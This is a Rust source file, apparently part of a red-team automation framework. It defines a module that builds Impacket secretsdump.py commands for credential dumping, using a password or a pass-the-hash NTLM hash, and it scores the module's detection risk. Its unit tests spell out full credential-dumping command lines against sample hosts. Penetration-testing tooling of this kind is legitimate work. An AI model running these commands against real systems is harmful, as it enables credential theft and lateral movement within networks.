use crate::backends::{Ability, AbilityParams, RiskScore};

pub struct ImpacketSecretsdump;

impl Ability for ImpacketSecretsdump {
    fn id(&self) -> &'static str { "impacket_secretsdump" }
    fn name(&self) -> &'static str { "Impacket secretsdump.py" }
    fn category(&self) -> &'static str { "credential-access" }

    fn build_command(&self, params: &AbilityParams) -> Result<String, String> {
        let target = params.get("target").ok_or("missing required param: target")?;
        let username = params.get("username").ok_or("missing required param: username")?;
        let domain = params.get("domain").unwrap_or("");
        let prefix = if domain.is_empty() { String::new() } else { format!("{domain}/") };
        match (params.get("password"), params.get("hash")) {
            (Some(pw), None) => Ok(format!("secretsdump.py {prefix}{username}:{pw}@{target}")),
            (None, Some(h)) => Ok(format!("secretsdump.py -hashes {h} {prefix}{username}@{target}")),
            (Some(_), Some(_)) => Err("provide only one of password or hash, not both".to_string()),
            (None, None) => Err("missing required param: password or hash".to_string()),
        }
    }

    fn editable_fields(&self) -> &'static [&'static str] {
        &["target", "username", "domain", "password", "hash"]
    }

    fn risk(&self) -> RiskScore {
        RiskScore { detection_risk: 0.6, reversibility: 1.0, blast_radius: 0.6 }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn builds_with_password_and_domain() {
        let p = AbilityParams::new()
            .with("target", "10.10.11.5")
            .with("username", "admin")
            .with("domain", "CORP")
            .with("password", "hunter2");
        assert_eq!(ImpacketSecretsdump.build_command(&p).unwrap(), "secretsdump.py CORP/admin:hunter2@10.10.11.5");
    }

    #[test]
    fn builds_with_hash_no_domain() {
        let p = AbilityParams::new()
            .with("target", "10.10.11.5")
            .with("username", "admin")
            .with("hash", "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0");
        assert_eq!(
            ImpacketSecretsdump.build_command(&p).unwrap(),
            "secretsdump.py -hashes aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 admin@10.10.11.5"
        );
    }

    #[test]
    fn rejects_both_password_and_hash() {
        let p = AbilityParams::new()
            .with("target", "10.10.11.5")
            .with("username", "admin")
            .with("password", "x")
            .with("hash", "y");
        assert_eq!(ImpacketSecretsdump.build_command(&p).unwrap_err(), "provide only one of password or hash, not both");
    }

    #[test]
    fn requires_password_or_hash() {
        let p = AbilityParams::new().with("target", "10.10.11.5").with("username", "admin");
        assert_eq!(ImpacketSecretsdump.build_command(&p).unwrap_err(), "missing required param: password or hash");
    }
}
